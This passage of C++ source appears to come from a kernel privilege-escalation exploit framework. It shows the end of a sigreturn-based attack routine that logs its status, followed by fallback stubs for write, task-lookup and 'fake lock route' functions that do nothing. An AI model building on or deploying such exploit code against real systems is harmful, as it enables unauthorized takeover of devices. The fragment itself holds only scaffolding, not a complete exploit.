            session::g_exploit_session.profile.sigreturn_layout(), backup);
        const route::RouteStatus status = run_route_lifecycle(context);
        pr_info("sigreturn route done calls=%d success=%d status=%d clean=%d/%d "
                "step=%d errno=%d\n",
                context.calls, context.successes, context.status.code,
                context.status.userspace_clean, context.status.kernel_disarmed,
                context.status.step, context.status.error_number);
        return status;
    }
#else
    Status sigreturn_attack_write(session::ExploitSession &,
                                  const memory::WriteRequest &) {
        return false;
    }

    uintptr_t sigreturn_image_address(uint64_t) { return 0; }

    uintptr_t sigreturn_find_task(pid_t) { return 0; }

    bool sigreturn_is_kernel_address(uintptr_t value) {
        return value >= 0xffff000000000000ULL;
    }

    route::RouteStatus do_sigreturn_fake_lock_route(
        const memory::WriteRequest *request) {
        (void) request;
        return RouteStatus{.code = ROUTE_UNSUPPORTED};
    }
#endif
} // namespace lsprivilege::route
